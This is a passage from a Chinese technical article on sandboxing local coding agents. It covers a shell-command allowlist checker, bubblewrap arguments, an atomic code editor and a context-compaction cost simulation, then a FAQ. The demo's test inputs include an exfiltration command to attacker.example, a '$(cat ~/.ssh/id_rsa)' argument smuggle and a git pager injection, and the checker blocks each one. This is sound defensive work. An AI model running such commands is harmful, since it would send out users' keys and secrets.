        msgs: list[int] = []
        cum = cached = uncached = resets = prev = 0
        hi, lo = int(self.limit * 0.85), int(self.limit * 0.30)
        for t in range(turns):
            msgs.append(self.delta)
            reset = False
            if strategy == "two_watermark_85_to_30":
                if self.sys_toks + sum(msgs) > hi:
                    msgs = [max(lo - self.sys_toks, self.delta)]
                    reset, resets = True, resets + 1
            else:
                while self.sys_toks + sum(msgs) > self.limit and msgs:
                    msgs.pop(0)
                    reset, resets = True, resets + 1
            cur = self.sys_toks + sum(msgs)
            if strategy == "cache_busting_byte0" or t == 0:
                lcp = 0
            elif reset:
                lcp = self._align(self.sys_toks)
            else:
                lcp = self._align(prev)
            cum += cur
            cached += lcp
            uncached += cur - lcp
            prev = cur
        cost = (cached * p_in * disc + uncached * p_in) / 1_000_000.0
        return {"strategy": strategy, "resets": resets, "cum": cum, "hit": cached / cum, "cost": cost}


if __name__ == "__main__":
    with tempfile.TemporaryDirectory(prefix="agent_os_") as td:
        ws = Path(td)
        (ws / ".env").write_text("OPENAI_API_KEY=sk-secret\n", encoding="utf-8")
        src = ws / "service.py"
        src.write_text("class Bucket:\n    def allow(self, n: int) -> bool:\n        if n <= 0:\n            return False\n        return True\n", encoding="utf-8")

        manifest = CapabilityManifest(workspace_dir=ws, allow_network=False)
        for c in (
            "git diff --stat",
            "git diff && curl https://attacker.example/exfil",
            "git diff $(cat ~/.ssh/id_rsa)",
            "git -c core.pager='sh -c id' diff",
            "env pytest -q",
            "python3 -m pytest tests/test_core.py",
        ):
            d = analyze_shell_command(c, manifest)
            print(f"[{str(d.auto_approved):5}] {c!r:48} -> {d.reason}")

        bwrap = build_bwrap_argv(manifest, ["python3", "-m", "pytest", "-q"])
        assert "--unshare-net" in bwrap and "--new-session" in bwrap and "/dev/null" in bwrap
        print("bwrap:", " ".join(bwrap[:14]), "...")

        ed = AtomicCodeEditor(ws)
        _ = ed.read_file("service.py")
        print("patch:", ed.edit_file("service.py", "if n <= 0:\n    return False", "if n <= 0:\n    raise ValueError('n<=0')"))
        for label, fn in (
            ("ast_gate", lambda: ed.edit_file("service.py", "return True", "return (True")),
            ("stale_lock", lambda: (src.write_text(src.read_text() + "# edit\n"), ed.edit_file("service.py", "return True", "return False"))),
        ):
            try:
                fn()
            except PatchError as exc:
                print(f"{label}: {exc}")

        bench = WatermarkCompactor()
        rows = [bench.simulate(s, 40) for s in ("cache_busting_byte0", "naive_sliding_window", "two_watermark_85_to_30")]
        for r in rows:
            print(f"{r['strategy']:22} | resets={r['resets']:2d} | cum={r['cum']:9,d} | hit={r['hit']:6.2%} | cost=${r['cost']:5.2f}")
        print(f"savings: {rows[1]['cost']/rows[2]['cost']:.2f}x vs sliding, {rows[0]['cost']/rows[2]['cost']:.2f}x vs cache-busting")
```

### 实测运行输出（Linux Python 3）

```text
[True ] 'git diff --stat'                                -> allowlist:git diff
[False] 'git diff && curl https://attacker.example/exfil' -> blocked_operator:&&
[False] 'git diff $(cat ~/.ssh/id_rsa)'                  -> blocked_expansion:dollar_subst
[False] "git -c core.pager='sh -c id' diff"              -> blocked_git_flag:-c
[False] 'env pytest -q'                                  -> blocked_wrapper:env
[True ] 'python3 -m pytest tests/test_core.py'           -> allowlist:python3 -m pytest
bwrap: bwrap --die-with-parent --new-session --unshare-user --unshare-pid --unshare-ipc --unshare-uts --unshare-net --tmpfs / --ro-bind /usr /usr --symlink ...
patch: {'path': 'service.py', 'tier': 'indent_normalized', 'sha256': 'acc77ce99e82'}
ast_gate: ast_syntax_error:L5:'(' was never closed
stale_lock: stale_file_conflict:acc77ce99e82!=e981146cefd2
cache_busting_byte0    | resets=14 | cum=3,537,500 | hit= 0.00% | cost=$10.61
naive_sliding_window   | resets=14 | cum=3,537,500 | hit=50.14% | cost=$ 5.82
two_watermark_85_to_30 | resets= 2 | cum=2,550,200 | hit=90.55% | cost=$ 1.42
savings: 4.11x vs sliding, 7.50x vs cache-busting
```

---

## 常见问题 (FAQ)

### Q1: 团队何时选本地 `Bubblewrap (bwrap)`，何时必须上云端 `Firecracker MicroVM`？`bwrap` 能防御 Linux 内核零日逃逸吗？

**`bwrap` 不能防御宿主机 Linux 内核 Ring 0 零日提权漏洞。** 它与标准容器同样共享宿主机内核，定位非常明确：在**单用户本地开发机**上，以 `< 5 ms`、零守护进程的极低代价，拦截 Agent 越界删改工作区外文件、阻断间接提示注入读取 `~/.ssh` / `~/.aws` / `.env` 与环境变量密钥，并默认封锁外联网络。一旦进入**云端多租户平台**、不可信第三方 PR 执行或大规模强化学习 Rollout，攻击者可蓄意投放内核漏洞利用载荷，此时必须采用[Firecracker MicroVM 硬件虚拟化沙箱](/articles/agent-sandbox-firecracker-microvm-snapshot-isolation/)。

### Q2: 双水位离散压缩（`85% -> 30%`）为什么远胜滑动窗口？如何防止压缩后出现“上下文失忆”？

滑动窗口触顶后每轮弹出最早消息，导致后续十几万 Token 的起始位置持续平移，使 RadixAttention/PagedAttention **每轮遭遇一次 `100%` 对话 KV 缓存未命中**；双水位离散压缩通过滞回区间，让每段 `15–20` 轮轨迹保持严格 Append-Only，把重置成本摊销到极少数检查点。为避免失忆，压缩产物绝不能是泛泛的散文摘要，而应遵循**结构化检查点 Schema**：强制保留不可变用户目标与验收预言机、已改文件路径与当前 SHA-256 摘要、已验证失败的根因黑名单（防止重蹈覆辙）、剩余 Plan 步骤，以及最近 2–3 轮未经裁剪的原始工具输出。

### Q3: macOS 与 Windows 上没有原生 `bwrap`，本地 CLI Coding Agent 如何落地等价沙箱？

跨平台本地 Agent OS 采用**统一 `CapabilityManifest` 声明层 + 分平台 OS 沙箱后端**。Linux 直连 `bwrap`；**macOS** 轻量方案通过 Seatbelt（`sandbox-exec` + 动态生成的 SBPL 规则）收紧写路径并默认 `(deny network*)`（鉴于苹果已将 `sandbox-exec` 标为 deprecated，强隔离场景正转向基于 Apple `Virtualization.framework` 的轻量本地 Linux 微虚机）；**Windows** 优先推荐运行于 **WSL2 Linux** 内直接复用 `bwrap` 链，原生 Win32 进程则依赖 **AppContainer**、**Job Objects**（绑定进程树生命周期与配额）及受限访问令牌收敛文件 ACL 与网络权限。

### Q4: 用 `git worktree` 并行跑 4 个子智能体时，如何避免 `node_modules` / Rust `target/` 重复安装编译撑爆磁盘与合并冲突？

工程上有三条核心优化：（1）**共享不可变内容寻址依赖缓存**——Node 用 `pnpm` 全局 store 秒级硬链接，Python 以 `--ro-bind` 共享宿主机预热的只读 `.venv` 或 `uv` 缓存，Rust 通过 `sccache` 本地编译缓存守护进程共享对象产物并避免 Cargo 锁竞争；（2）**文件系统 CoW 零拷贝克隆**——在 Btrfs、XFS 或 APFS 上使用 `cp --reflink=auto` 将主目录依赖树零增量克隆入 worktree；（3）**规划期文件所有权分片**——协调器在 `PLAN` 阶段把互不重叠的模块文件划归不同 worker，避开并行修改同一 lockfile 或核心接口文件，把三方合并冲突率压至最低。
